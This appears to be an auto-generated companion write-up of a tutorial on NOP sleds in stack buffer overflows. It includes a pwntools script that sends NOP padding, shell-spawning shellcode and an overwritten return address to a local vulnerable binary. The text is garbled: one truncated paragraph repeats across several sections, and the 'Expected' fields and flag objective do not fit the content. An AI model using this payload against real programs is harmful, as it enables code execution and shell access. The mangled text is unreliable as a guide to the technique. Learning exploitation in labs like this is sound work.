# NOPs

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-720816A6D26D231B`
> Repository: ir0nstone/cybersec-notes
> Original path: binexp/stack/nops.md
> Source: https://github.com/ir0nstone/cybersec-notes/blob/9606cbb4d8cbef2cc7f33cc85e3391d218e576fa/binexp/stack/nops.md
> License: GPL
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** Unknown
**Difficulty:** 

## Description

We can make slight changes to our exploit to do two things: Add a large number of NOPs on the left Adjust our return pointer to point at the middle of the NOPs rather than the buffer start {% hint style="warning" %} Make sure ASLR is still disabled. If you have to disable it again, you may have to readjust your previous exploit as the buffer location my be different. {% endhint %} {% hint style="warning" %} It's probably worth mentioning that shellcode with NOPs is not failsafe; if you receive unexpected errors padding with NOPs but the shellcode worked before, try reducing the length of the nopsled as it may be tampering with other things on the stack {% endhint %} Note that NOPs are only \

## Concept

We can make slight changes to our exploit to do two things: Add a large number of NOPs on the left Adjust our return pointer to point at the middle of the NOPs rather than the buffer start {% hint style="warning" %} Make sure ASLR is still disabled. If you have to disable it again, you may have to readjust your previous exploit as the buffer location my be different. {% endhint %} {% hint style="warning" %} It's probably worth mentioning that shellcode with NOPs is not failsafe; if you receive unexpected errors padding with NOPs but the shellcode worked before, try reducing the length of the nopsled as it may be tampering with other things on the stack {% endhint %} Note that NOPs are only \

## Objective

Reproduce the documented solution for NOPs and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Updating our Shellcode Exploit
- Updating our Shellcode Exploit (command 2)

## Tools

python, pwntools

## Phases

### exploitation: Updating our Shellcode Exploit

We can make slight changes to our exploit to do two things: Add a large number of NOPs on the left Adjust our return pointer to point at the middle of the NOPs rather than the buffer start {% hint style="warning" %} Make sure ASLR is still disabled. If you have to disable it again, you may have to readjust your previous exploit as the buffer location my be different. {% endhint %} {% hint style="warning" %} It's probably worth mentioning that shellcode with NOPs is not failsafe; if you receive u

```python
from pwn import *

context.binary = ELF('./vuln')

p = process()

payload = b'\x90' * 240                 # The NOPs
payload += asm(shellcraft.sh())         # The shellcode
payload = payload.ljust(312, b'A')      # Padding
payload += p32(0xffffcfb4 + 120)        # Address of the buffer + half nop length

log.info(p.clean())

p.sendline(payload)

p.interactive()
```

**Expected:** return pointer to point at the middle of the NOPs rather than the buffer start {% hint style="warning" %} Make sure ASLR is still disabled.

### exploitation: Updating our Shellcode Exploit (command 2)

We can make slight changes to our exploit to do two things: Add a large number of NOPs on the left Adjust our return pointer to point at the middle of the NOPs rather than the buffer start {% hint style="warning" %} Make sure ASLR is still disabled. If you have to disable it again, you may have to readjust your previous exploit as the buffer location my be different. {% endhint %} {% hint style="warning" %} It's probably worth mentioning that shellcode with NOPs is not failsafe; if you receive u

```python
nop = asm(shellcraft.nop())
```

**Expected:** return pointer to point at the middle of the NOPs rather than the buffer start {% hint style="warning" %} Make sure ASLR is still disabled.

## Source

- Repository: `ir0nstone/cybersec-notes`
- Path: `binexp/stack/nops.md`
- Commit: `9606cbb4d8cbef2cc7f33cc85e3391d218e576fa`
- URL: https://github.com/ir0nstone/cybersec-notes/blob/9606cbb4d8cbef2cc7f33cc85e3391d218e576fa/binexp/stack/nops.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
